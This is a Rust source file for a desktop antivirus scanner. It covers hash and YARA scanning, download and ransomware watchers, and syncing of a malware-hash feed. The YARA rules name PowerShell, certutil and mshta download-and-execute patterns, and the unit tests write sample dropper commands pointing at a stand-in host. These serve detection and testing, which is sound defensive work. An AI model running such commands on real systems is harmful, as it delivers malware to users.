use crate::db::{get_setting_bool, insert_incident, DbState};
use crate::error::{AppError, AppResult};
use crate::quarantine::compute_sha256;
use chrono::{DateTime, Utc};
use notify::{Event, EventKind, RecommendedWatcher, RecursiveMode, Watcher};
use rayon::prelude::*;
use rusqlite::params;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::fs;
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use tauri::{AppHandle, Emitter, Manager, State};
use walkdir::WalkDir;

pub struct ScannerState {
    pub cancel_flag: Arc<AtomicBool>,
    pub active_scan: Mutex<Option<i64>>,
}

impl Default for ScannerState {
    fn default() -> Self {
        Self {
            cancel_flag: Arc::new(AtomicBool::new(false)),
            active_scan: Mutex::new(None),
        }
    }
}

#[derive(Debug, Serialize, Clone)]
pub struct ScanProgressPayload {
    pub scan_id: i64,
    pub files_scanned: u64,
    pub current_path: String,
}

#[derive(Debug, Serialize, Clone)]
pub struct ThreatFoundPayload {
    pub scan_id: i64,
    pub file_path: String,
    pub sha256: String,
    pub threat_name: String,
}

#[derive(Debug, Serialize, Clone)]
pub struct ScanCompletedPayload {
    pub scan_id: i64,
    pub files_scanned: u64,
    pub threats_found: u64,
    pub duration_ms: u128,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct ScanHistoryRecord {
    pub id: i64,
    pub scan_type: String,
    pub target_path: Option<String>,
    pub files_scanned: i64,
    pub threats_found: i64,
    pub bytes_reclaimed: i64,
    pub duration_ms: i64,
    pub status: String,
    pub started_at: String,
    pub finished_at: Option<String>,
}

const EICAR_SHA256: &str = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f";

const BUILTIN_YARA_RULES: &str = r#"
rule ClearGuard_PS_Remote_Dropper {
    strings:
        $iex1 = "Invoke-Expression" nocase
        $iex2 = "iex(" nocase
        $iex3 = "iex " nocase
        $net1 = "http://" nocase
        $net2 = "https://" nocase
        $net3 = "DownloadString" nocase
        $net4 = "DownloadFile" nocase
        $b64  = "FromBase64String" nocase
    condition:
        any of ($iex*) and (any of ($net*) or $b64)
}

rule ClearGuard_Certutil_Downloader {
    strings:
        $c = "certutil" nocase
        $u = "-urlcache" nocase
        $h = "http" nocase
    condition:
        $c and $u and $h
}

rule ClearGuard_Mshta_Remote_Loader {
    strings:
        $m = "mshta" nocase
        $h = "http" nocase
        $s1 = "WScript.Shell" nocase
        $s2 = "ActiveXObject" nocase
    condition:
        $m and $h and any of ($s*)
}
"#;

pub fn compile_builtin_yara_rules() -> Option<yara_x::Rules> {
    let mut compiler = yara_x::Compiler::new();
    compiler.add_source(BUILTIN_YARA_RULES).ok()?;
    Some(compiler.build())
}

#[derive(Debug, Serialize, Clone)]
pub struct SignatureStats {
    pub total_signatures: i64,
    pub last_updated: Option<String>,
}

#[derive(Debug, Serialize, Clone)]
pub struct SignatureSyncResult {
    pub total_signatures: i64,
    pub newly_added: usize,
}

fn load_signature_map(db: &DbState) -> std::collections::HashMap<String, String> {
    let Ok(conn) = db.conn.lock() else {
        return std::collections::HashMap::new();
    };
    let Ok(mut stmt) = conn.prepare("SELECT sha256, label FROM malware_signatures") else {
        return std::collections::HashMap::new();
    };
    stmt.query_map([], |row| Ok((row.get::<_, String>(0)?, row.get::<_, String>(1)?)))
        .map(|rows| rows.filter_map(|r| r.ok()).collect())
        .unwrap_or_default()
}

pub fn evaluate_file(
    path: &Path,
    sig_map: Option<&std::collections::HashMap<String, String>>,
    yara_rules: Option<&yara_x::Rules>,
) -> Option<(String, String)> {
    let meta = fs::metadata(path).ok()?;
    if !meta.is_file() || meta.len() > 50 * 1024 * 1024 {
        return None;
    }

    let hash = compute_sha256(path).ok()?;
    if let Some(map) = sig_map {
        if let Some(label) = map.get(&hash) {
            return Some((hash, label.clone()));
        }
    } else if hash == EICAR_SHA256 {
        return Some((hash, "EICAR-Test-File".to_string()));
    }

    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();

    let lower_path = path.to_string_lossy().to_ascii_lowercase();
    let in_trusted_dir = lower_path.starts_with("c:\\windows\\")
        || lower_path.starts_with("c:\\program files\\")
        || lower_path.starts_with("c:\\program files (x86)\\")
        || lower_path.starts_with("c:\\programdata\\")
        || lower_path.contains("\\appdata\\local\\programs\\")
        || lower_path.contains("\\node_modules\\")
        || lower_path.contains("\\.git\\");

    if !in_trusted_dir && matches!(ext.as_str(), "ps1" | "bat" | "cmd" | "vbs" | "hta") {
        if let Some(rules) = yara_rules {
            if meta.len() <= 10 * 1024 * 1024 {
                if let Ok(bytes) = fs::read(path) {
                    let mut yara_scanner = yara_x::Scanner::new(rules);
                    if let Ok(scan_res) = yara_scanner.scan(&bytes) {
                        if let Some(matched) = scan_res.matching_rules().next() {
                            return Some((hash, format!("YARA.{}", matched.identifier())));
                        }
                    }
                }
            }
        }
    }

    None
}

fn quick_scan_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    for env_key in ["TEMP", "TMP"] {
        if let Some(p) = std::env::var_os(env_key) {
            roots.push(PathBuf::from(p));
        }
    }
    if let Some(profile) = std::env::var_os("USERPROFILE") {
        let base = PathBuf::from(profile);
        roots.push(base.join("Downloads"));
        roots.push(
            base.join("AppData")
                .join("Roaming")
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup"),
        );
    }
    roots
}

#[tauri::command]
pub fn start_scan(
    app: AppHandle,
    db: State<'_, DbState>,
    scanner: State<'_, ScannerState>,
    mode: String,
    target_path: Option<String>,
) -> AppResult<i64> {
    if !matches!(mode.as_str(), "quick" | "custom" | "full") {
        return Err(AppError::Validation("Invalid scan mode".into()));
    }

    let roots: Vec<PathBuf> = match mode.as_str() {
        "quick" => quick_scan_roots(),
        "custom" => {
            let p = target_path
                .clone()
                .ok_or_else(|| AppError::Validation("target_path is required for custom scan".into()))?;
            let path = PathBuf::from(&p);
            if !path.exists() {
                return Err(AppError::Validation("Target path does not exist".into()));
            }
            vec![path]
        }
        "full" => vec![PathBuf::from(
            std::env::var_os("SystemDrive")
                .map(|s| format!("{}\\", s.to_string_lossy()))
                .unwrap_or_else(|| "C:\\".to_string()),
        )],
        _ => unreachable!(),
    };

    let started_at = Utc::now().to_rfc3339();
    let scan_id = {
        let conn = db
            .conn
            .lock()
            .map_err(|_| AppError::Operation("Database lock poisoned".into()))?;
        conn.execute(
            "INSERT INTO scan_history (scan_type, target_path, status, started_at) VALUES (?1, ?2, 'completed', ?3)",
            params![mode, target_path, started_at],
        )?;
        conn.last_insert_rowid()
    };

    scanner.cancel_flag.store(false, Ordering::SeqCst);
    if let Ok(mut active) = scanner.active_scan.lock() {
        *active = Some(scan_id);
    }

    let sig_map = Arc::new(load_signature_map(&db));
    let yara_rules = Arc::new(compile_builtin_yara_rules());
    let cancel_flag = Arc::clone(&scanner.cancel_flag);
    let app_handle = app.clone();

    std::thread::spawn(move || {
        let start = std::time::Instant::now();
        let files: Vec<PathBuf> = roots
            .iter()
            .flat_map(|root| {
                WalkDir::new(root)
                    .max_depth(6)
                    .into_iter()
                    .filter_map(|e| e.ok())
                    .filter(|e| e.file_type().is_file())
                    .map(|e| e.into_path())
            })
            .collect();

        let scanned = AtomicU64::new(0);
        let threats = AtomicU64::new(0);

        files.par_iter().for_each(|path| {
            if cancel_flag.load(Ordering::Relaxed) {
                return;
            }
            let count = scanned.fetch_add(1, Ordering::Relaxed) + 1;
            if count.is_multiple_of(25) {
                let _ = app_handle.emit(
                    "scan:progress",
                    ScanProgressPayload {
                        scan_id,
                        files_scanned: count,
                        current_path: path.to_string_lossy().to_string(),
                    },
                );
            }
            if let Some((sha256, threat_name)) =
                evaluate_file(path, Some(&sig_map), yara_rules.as_ref().as_ref())
            {
                threats.fetch_add(1, Ordering::Relaxed);
                let _ = app_handle.emit(
                    "scan:threat_found",
                    ThreatFoundPayload {
                        scan_id,
                        file_path: path.to_string_lossy().to_string(),
                        sha256,
                        threat_name,
                    },
                );
            }
        });

        let files_scanned = scanned.load(Ordering::Relaxed);
        let threats_found = threats.load(Ordering::Relaxed);
        let duration_ms = start.elapsed().as_millis();
        let status = if cancel_flag.load(Ordering::Relaxed) {
            "cancelled"
        } else {
            "completed"
        };

        if let Some(db_state) = app_handle.try_state::<DbState>() {
            if let Ok(conn) = db_state.conn.lock() {
                let finished_at = Utc::now().to_rfc3339();
                let _ = conn.execute(
                    "UPDATE scan_history SET files_scanned = ?1, threats_found = ?2, duration_ms = ?3, status = ?4, finished_at = ?5 WHERE id = ?6",
                    params![
                        files_scanned as i64,
                        threats_found as i64,
                        duration_ms as i64,
                        status,
                        finished_at,
                        scan_id
                    ],
                );
            }
        }

        let _ = app_handle.emit(
            "scan:completed",
            ScanCompletedPayload {
                scan_id,
                files_scanned,
                threats_found,
                duration_ms,
            },
        );
    });

    Ok(scan_id)
}

#[tauri::command]
pub fn cancel_scan(scanner: State<'_, ScannerState>) -> AppResult<()> {
    scanner.cancel_flag.store(true, Ordering::SeqCst);
    Ok(())
}

#[tauri::command]
pub fn list_scan_history(db: State<'_, DbState>) -> AppResult<Vec<ScanHistoryRecord>> {
    let conn = db
        .conn
        .lock()
        .map_err(|_| AppError::Operation("Database lock poisoned".into()))?;
    let mut stmt = conn.prepare(
        "SELECT id, scan_type, target_path, files_scanned, threats_found, bytes_reclaimed, duration_ms, status, started_at, finished_at
         FROM scan_history ORDER BY id DESC LIMIT 30",
    )?;
    let rows = stmt
        .query_map([], |row| {
            Ok(ScanHistoryRecord {
                id: row.get(0)?,
                scan_type: row.get(1)?,
                target_path: row.get(2)?,
                files_scanned: row.get(3)?,
                threats_found: row.get(4)?,
                bytes_reclaimed: row.get(5)?,
                duration_ms: row.get(6)?,
                status: row.get(7)?,
                started_at: row.get(8)?,
                finished_at: row.get(9)?,
            })
        })?
        .collect::<Result<Vec<_>, _>>()?;
    Ok(rows)
}

/// Starts an event-driven watcher on Downloads and Temp for newly created executables/scripts.
pub fn spawn_download_watcher(app: AppHandle) {
    std::thread::spawn(move || {
        let watch_dirs: Vec<PathBuf> = quick_scan_roots()
            .into_iter()
            .filter(|p| p.exists())
            .collect();

        if watch_dirs.is_empty() {
            return;
        }

        let (tx, rx) = std::sync::mpsc::channel::<notify::Result<Event>>();
        let mut watcher: RecommendedWatcher = match Watcher::new(tx, notify::Config::default()) {
            Ok(w) => w,
            Err(_) => return,
        };

        for dir in &watch_dirs {
            let mode = if dir.to_string_lossy().to_ascii_lowercase().contains("downloads") {
                RecursiveMode::Recursive
            } else {
                RecursiveMode::NonRecursive
            };
            let _ = watcher.watch(dir, mode);
        }

        let watched_exts: HashSet<&'static str> =
            ["exe", "msi", "bat", "cmd", "ps1", "vbs", "hta", "scr"]
                .into_iter()
                .collect();

        let in_flight: Arc<Mutex<HashSet<PathBuf>>> = Arc::new(Mutex::new(HashSet::new()));
        let yara_rules = Arc::new(compile_builtin_yara_rules());
        let (job_tx, job_rx) = std::sync::mpsc::sync_channel::<PathBuf>(64);
        let shared_rx = Arc::new(Mutex::new(job_rx));

        // Bounded 2-worker pool so mass file extractions never spike threads/CPU/RAM
        for _ in 0..2 {
            let rx_clone = Arc::clone(&shared_rx);
            let app_clone = app.clone();
            let in_flight_clone = Arc::clone(&in_flight);
            let rules_clone = Arc::clone(&yara_rules);

            std::thread::spawn(move || loop {
                let next_path = {
                    let Ok(guard) = rx_clone.lock() else { break };
                    guard.recv()
                };
                let Ok(path) = next_path else { break };

                if wait_until_file_stable(&path) {
                    let sig_map = app_clone
                        .try_state::<DbState>()
                        .map(|db| load_signature_map(&db));

                    if let Some((_hash, threat_name)) =
                        evaluate_file(&path, sig_map.as_ref(), rules_clone.as_ref().as_ref())
                    {
                        if let Some(db_state) = app_clone.try_state::<DbState>() {
                            if let Ok(conn) = db_state.conn.lock() {
                                let target_str = path.to_string_lossy().to_string();
                                if let Ok(incident) = insert_incident(
                                    &conn,
                                    "malware_download",
                                    "high",
                                    None,
                                    None,
                                    None,
                                    Some(&target_str),
                                    "alerted",
                                    &format!("Suspicious downloaded file detected: {}", threat_name),
                                ) {
                                    crate::shield::notify_windows_toast(
                                        "ClearGuard: Suspicious Download",
                                        &format!("{} ({})", threat_name, target_str),
                                    );
                                    let _ = app_clone.emit("security:incident_detected", incident);
                                }
                            }
                        }
                    }
                }

                if let Ok(mut guard) = in_flight_clone.lock() {
                    guard.remove(&path);
                }
            });
        }

        for res in rx {
            let Ok(event) = res else { continue };
            if !matches!(event.kind, EventKind::Create(_) | EventKind::Modify(_)) {
                continue;
            }

            let enabled = app
                .try_state::<DbState>()
                .and_then(|db| db.conn.lock().ok().map(|c| get_setting_bool(&c, "guard_download", true)))
                .unwrap_or(true);

            if !enabled {
                continue;
            }

            for path in event.paths {
                let ext = path
                    .extension()
                    .and_then(|e| e.to_str())
                    .map(|s| s.to_ascii_lowercase())
                    .unwrap_or_default();

                if !watched_exts.contains(ext.as_str()) {
                    continue;
                }

                let Ok(mut guard) = in_flight.lock() else { continue };
                if guard.contains(&path) {
                    continue;
                }
                if job_tx.try_send(path.clone()).is_ok() {
                    guard.insert(path);
                }
            }
        }
    });
}

/// Waits up to 60s for a newly written/renamed download to finish flushing and unlock.
fn wait_until_file_stable(path: &Path) -> bool {
    let mut prev: Option<(u64, std::time::SystemTime)> = None;
    for _ in 0..120 {
        if !path.exists() {
            return false;
        }
        if let Ok(meta) = fs::metadata(path) {
            if meta.is_file() {
                if let Ok(mtime) = meta.modified() {
                    let cur = (meta.len(), mtime);
                    if prev == Some(cur) && fs::File::open(path).is_ok() {
                        return true;
                    }
                    prev = Some(cur);
                }
            }
        }
        std::thread::sleep(std::time::Duration::from_millis(500));
    }
    false
}

#[tauri::command]
pub fn get_signature_stats(db: State<'_, DbState>) -> AppResult<SignatureStats> {
    let conn = db
        .conn
        .lock()
        .map_err(|_| AppError::Operation("Database lock poisoned".into()))?;
    let total_signatures: i64 = conn
        .query_row("SELECT COUNT(*) FROM malware_signatures", [], |r| r.get(0))
        .unwrap_or(0);
    let last_sync: Option<String> = conn
        .query_row(
            "SELECT value FROM app_settings WHERE key = 'last_signature_sync_at'",
            [],
            |r| r.get(0),
        )
        .ok();
    let last_updated: Option<String> = last_sync.or_else(|| {
        conn.query_row("SELECT MAX(added_at) FROM malware_signatures", [], |r| r.get(0))
            .ok()
            .flatten()
    });
    Ok(SignatureStats {
        total_signatures,
        last_updated,
    })
}

const SIGNATURE_FEED_URL: &str =
    "https://raw.githubusercontent.com/romainmarcoux/malicious-hash/main/full-hash-sha256-aa.txt";

fn fetch_threat_signatures_blocking(
    cached_etag: Option<&str>,
) -> AppResult<Option<(Vec<String>, Option<String>)>> {
    let agent = ureq::AgentBuilder::new()
        .timeout(std::time::Duration::from_secs(25))
        .build();
    let mut req = agent
        .get(SIGNATURE_FEED_URL)
        .set("User-Agent", "ClearGuard-Scanner/0.6");
    if let Some(etag) = cached_etag.filter(|e| !e.trim().is_empty()) {
        req = req.set("If-None-Match", etag);
    }

    let resp = match req.call() {
        Ok(r) => r,
        Err(ureq::Error::Status(304, _)) => return Ok(None),
        Err(e) => {
            return Err(AppError::Operation(format!(
                "Failed to fetch threat signature feed: {}",
                e
            )));
        }
    };

    if resp.status() == 304 {
        return Ok(None);
    }

    let new_etag = resp.header("ETag").map(|s| s.trim().to_string());
    let reader = BufReader::new(resp.into_reader());
    let mut parsed = Vec::new();
    for line in reader.lines() {
        let Ok(l) = line else { break };
        let trimmed = l.trim();
        if trimmed.len() == 64 && trimmed.bytes().all(|b| b.is_ascii_hexdigit()) {
            parsed.push(trimmed.to_ascii_lowercase());
            if parsed.len() >= 5000 {
                break;
            }
        }
    }

    Ok(Some((parsed, new_etag)))
}

fn read_cached_signature_etag(conn: &rusqlite::Connection) -> Option<String> {
    conn.query_row(
        "SELECT value FROM app_settings WHERE key = 'signature_feed_etag'",
        [],
        |r| r.get::<_, String>(0),
    )
    .ok()
    .map(|s| s.trim().to_string())
    .filter(|s| !s.is_empty())
}

fn touch_signature_sync_timestamp(conn: &rusqlite::Connection) -> AppResult<SignatureSyncResult> {
    let now = Utc::now().to_rfc3339();
    conn.execute(
        "INSERT INTO app_settings (key, value, updated_at) VALUES ('last_signature_sync_at', ?1, ?1) ON CONFLICT(key) DO UPDATE SET value = excluded.value, updated_at = excluded.updated_at",
        params![now],
    )?;
    let total_signatures: i64 = conn
        .query_row("SELECT COUNT(*) FROM malware_signatures", [], |r| r.get(0))
        .unwrap_or(0);
    Ok(SignatureSyncResult {
        total_signatures,
        newly_added: 0,
    })
}

fn store_threat_signatures(
    conn: &rusqlite::Connection,
    hashes: &[String],
    etag: Option<&str>,
) -> AppResult<SignatureSyncResult> {
    let now = Utc::now().to_rfc3339();
    let mut newly_added = 0usize;

    let tx = conn.unchecked_transaction()?;
    {
        let mut stmt = tx.prepare(
            "INSERT OR IGNORE INTO malware_signatures (sha256, label, source, added_at) VALUES (?1, 'MaliciousHash.SHA256', 'public-feed', ?2)",
        )?;
        for h in hashes {
            if stmt.execute(params![h, now])? > 0 {
                newly_added += 1;
            }
        }
        tx.execute(
            "INSERT INTO app_settings (key, value, updated_at) VALUES ('last_signature_sync_at', ?1, ?1) ON CONFLICT(key) DO UPDATE SET value = excluded.value, updated_at = excluded.updated_at",
            params![now],
        )?;
        if let Some(tag) = etag.filter(|e| !e.trim().is_empty()) {
            tx.execute(
                "INSERT INTO app_settings (key, value, updated_at) VALUES ('signature_feed_etag', ?1, ?2) ON CONFLICT(key) DO UPDATE SET value = excluded.value, updated_at = excluded.updated_at",
                params![tag, now],
            )?;
        }
    }
    tx.commit()?;

    let total_signatures: i64 = conn
        .query_row("SELECT COUNT(*) FROM malware_signatures", [], |r| r.get(0))
        .unwrap_or(0);

    Ok(SignatureSyncResult {
        total_signatures,
        newly_added,
    })
}

fn is_signature_sync_due(conn: &rusqlite::Connection) -> bool {
    if !get_setting_bool(conn, "auto_update_signatures", true) {
        return false;
    }

    let last_str: String = conn
        .query_row(
            "SELECT value FROM app_settings WHERE key = 'last_signature_sync_at'",
            [],
            |r| r.get(0),
        )
        .unwrap_or_default();

    if last_str.trim().is_empty() {
        return true;
    }

    if let Ok(last_dt) = DateTime::parse_from_rfc3339(&last_str) {
        let elapsed = Utc::now().signed_duration_since(last_dt.with_timezone(&Utc));
        return elapsed.num_hours() >= 24;
    }

    true
}

#[tauri::command]
pub async fn sync_threat_signatures(db: State<'_, DbState>) -> AppResult<SignatureSyncResult> {
    let cached_etag = {
        let conn = db
            .conn
            .lock()
            .map_err(|_| AppError::Operation("Database lock poisoned".into()))?;
        read_cached_signature_etag(&conn)
    };

    let fetched = tauri::async_runtime::spawn_blocking(move || {
        fetch_threat_signatures_blocking(cached_etag.as_deref())
    })
    .await
    .map_err(|e| AppError::Operation(format!("Signature sync task failed: {}", e)))??;

    let conn = db
        .conn
        .lock()
        .map_err(|_| AppError::Operation("Database lock poisoned".into()))?;

    match fetched {
        Some((hashes, new_etag)) => store_threat_signatures(&conn, &hashes, new_etag.as_deref()),
        None => touch_signature_sync_timestamp(&conn),
    }
}

/// Automatically refreshes SHA-256 threat signatures every 24 hours in the background.
pub fn spawn_signature_auto_updater(app: AppHandle) {
    std::thread::spawn(move || {
        // Delay initial check so app startup stays fast and responsive
        std::thread::sleep(std::time::Duration::from_secs(30));

        loop {
            let sync_ctx = app.try_state::<DbState>().and_then(|db| {
                let conn = db.conn.lock().ok()?;
                if is_signature_sync_due(&conn) {
                    Some(read_cached_signature_etag(&conn))
                } else {
                    None
                }
            });

            if let Some(cached_etag) = sync_ctx {
                if let Ok(fetched) = fetch_threat_signatures_blocking(cached_etag.as_deref()) {
                    if let Some(db) = app.try_state::<DbState>() {
                        if let Ok(conn) = db.conn.lock() {
                            let res = match fetched {
                                Some((hashes, new_etag)) => {
                                    store_threat_signatures(&conn, &hashes, new_etag.as_deref())
                                }
                                None => touch_signature_sync_timestamp(&conn),
                            };
                            if let Ok(payload) = res {
                                let _ = app.emit("scanner:signatures_updated", payload);
                            }
                        }
                    }
                }
            }

            std::thread::sleep(std::time::Duration::from_secs(3600));
        }
    });
}

/// Watches Documents and Desktop for ransomware-like extensions or sudden mass file modifications.
pub fn spawn_ransomware_guard(app: AppHandle) {
    std::thread::spawn(move || {
        let Some(profile) = std::env::var_os("USERPROFILE").map(PathBuf::from) else {
            return;
        };
        let watch_dirs = [profile.join("Documents"), profile.join("Desktop")];
        let existing_dirs: Vec<PathBuf> = watch_dirs.into_iter().filter(|p| p.exists()).collect();
        if existing_dirs.is_empty() {
            return;
        }

        let (tx, rx) = std::sync::mpsc::channel::<notify::Result<Event>>();
        let mut watcher: RecommendedWatcher = match Watcher::new(tx, notify::Config::default()) {
            Ok(w) => w,
            Err(_) => return,
        };
        for dir in &existing_dirs {
            let _ = watcher.watch(dir, RecursiveMode::Recursive);
        }

        let ransom_exts: HashSet<&'static str> =
            ["locked", "crypted", "enc", "ransom", "wannacry", "locky"]
                .into_iter()
                .collect();

        let mut window_start = std::time::Instant::now();
        let mut modified_in_window: HashSet<PathBuf> = HashSet::new();
        let mut last_burst_alert = std::time::Instant::now() - std::time::Duration::from_secs(60);

        for res in rx {
            let Ok(event) = res else { continue };
            if !matches!(event.kind, EventKind::Create(_) | EventKind::Modify(_)) {
                continue;
            }

            let enabled = app
                .try_state::<DbState>()
                .and_then(|db| db.conn.lock().ok().map(|c| get_setting_bool(&c, "guard_ransomware", true)))
                .unwrap_or(true);
            if !enabled {
                continue;
            }

            if window_start.elapsed() > std::time::Duration::from_secs(3) {
                window_start = std::time::Instant::now();
                modified_in_window.clear();
            }

            for path in event.paths {
                let ext = path
                    .extension()
                    .and_then(|e| e.to_str())
                    .map(|s| s.to_ascii_lowercase())
                    .unwrap_or_default();

                if ransom_exts.contains(ext.as_str()) {
                    if let Some(db_state) = app.try_state::<DbState>() {
                        if let Ok(conn) = db_state.conn.lock() {
                            let p_str = path.to_string_lossy().to_string();
                            if let Ok(inc) = insert_incident(
                                &conn,
                                "ransomware_alert",
                                "critical",
                                None,
                                None,
                                None,
                                Some(&p_str),
                                "alerted",
                                &format!("Suspicious ransomware extension (.{}) detected", ext),
                            ) {
                                crate::shield::notify_windows_toast(
                                    "ClearGuard: Ransomware Alert",
                                    &format!("Suspicious .{} file detected in {}", ext, p_str),
                                );
                                let _ = app.emit("security:incident_detected", inc);
                            }
                        }
                    }
                    continue;
                }

                modified_in_window.insert(path);
                if modified_in_window.len() >= 25
                    && last_burst_alert.elapsed() > std::time::Duration::from_secs(30)
                {
                    last_burst_alert = std::time::Instant::now();
                    if let Some(db_state) = app.try_state::<DbState>() {
                        if let Ok(conn) = db_state.conn.lock() {
                            if let Ok(inc) = insert_incident(
                                &conn,
                                "ransomware_alert",
                                "high",
                                None,
                                None,
                                None,
                                None,
                                "alerted",
                                "Rapid mass file modification burst detected in Documents/Desktop",
                            ) {
                                crate::shield::notify_windows_toast(
                                    "ClearGuard: Mass File Modification",
                                    "Rapid file changes detected in Documents/Desktop",
                                );
                                let _ = app.emit("security:incident_detected", inc);
                            }
                        }
                    }
                }
            }
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn evaluates_eicar_and_avoids_benign_script_false_positive() {
        let dir = std::env::temp_dir().join("clearguard_scanner_test");
        let _ = fs::create_dir_all(&dir);

        let yara_rules = compile_builtin_yara_rules();
        assert!(yara_rules.is_some());

        let eicar_path = dir.join("eicar.txt");
        fs::write(
            &eicar_path,
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
        )
        .unwrap();
        let res = evaluate_file(&eicar_path, None, yara_rules.as_ref());
        assert!(res.is_some());
        assert_eq!(res.unwrap().1, "EICAR-Test-File");

        let benign_ps1 = dir.join("benign.ps1");
        fs::write(&benign_ps1, b"Write-Output 'Hello World'\nGet-Date").unwrap();
        assert!(evaluate_file(&benign_ps1, None, yara_rules.as_ref()).is_none());

        let dropper_ps1 = dir.join("dropper.ps1");
        fs::write(
            &dropper_ps1,
            b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/p.ps1')",
        )
        .unwrap();
        let dropper_res = evaluate_file(&dropper_ps1, None, yara_rules.as_ref());
        assert!(dropper_res.is_some());
        assert_eq!(dropper_res.unwrap().1, "YARA.ClearGuard_PS_Remote_Dropper");

        let certutil_bat = dir.join("dl.bat");
        fs::write(&certutil_bat, b"certutil -urlcache -split -f http://example.invalid/a.exe").unwrap();
        let certutil_res = evaluate_file(&certutil_bat, None, yara_rules.as_ref());
        assert!(certutil_res.is_some());
        assert_eq!(certutil_res.unwrap().1, "YARA.ClearGuard_Certutil_Downloader");

        let mshta_hta = dir.join("evil.hta");
        fs::write(&mshta_hta, b"mshta http://example.invalid/a.hta WScript.Shell").unwrap();
        let mshta_res = evaluate_file(&mshta_hta, None, yara_rules.as_ref());
        assert!(mshta_res.is_some());
        assert_eq!(mshta_res.unwrap().1, "YARA.ClearGuard_Mshta_Remote_Loader");

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_signature_sync_store_and_schedule() {
        let conn = rusqlite::Connection::open_in_memory().unwrap();
        conn.execute_batch(
            "CREATE TABLE app_settings (key TEXT PRIMARY KEY, value TEXT NOT NULL, updated_at TEXT NOT NULL);
             CREATE TABLE malware_signatures (
                 sha256 TEXT PRIMARY KEY,
                 label TEXT NOT NULL,
                 source TEXT NOT NULL,
                 added_at TEXT NOT NULL
             );",
        )
        .unwrap();

        assert!(is_signature_sync_due(&conn));
        assert!(read_cached_signature_etag(&conn).is_none());

        let hashes = vec!["a".repeat(64), "b".repeat(64)];
        let res1 = store_threat_signatures(&conn, &hashes, Some("\"etag-v1\"")).unwrap();
        assert_eq!(res1.newly_added, 2);
        assert_eq!(res1.total_signatures, 2);
        assert_eq!(read_cached_signature_etag(&conn).as_deref(), Some("\"etag-v1\""));

        // Immediately after syncing, another auto-sync should not be due for 24h
        assert!(!is_signature_sync_due(&conn));

        // Deduplication on repeated hash insert + 304 Not Modified timestamp touch
        let res2 = store_threat_signatures(&conn, &hashes, None).unwrap();
        assert_eq!(res2.newly_added, 0);
        assert_eq!(res2.total_signatures, 2);
        let res3 = touch_signature_sync_timestamp(&conn).unwrap();
        assert_eq!(res3.newly_added, 0);
        assert_eq!(res3.total_signatures, 2);
    }
}
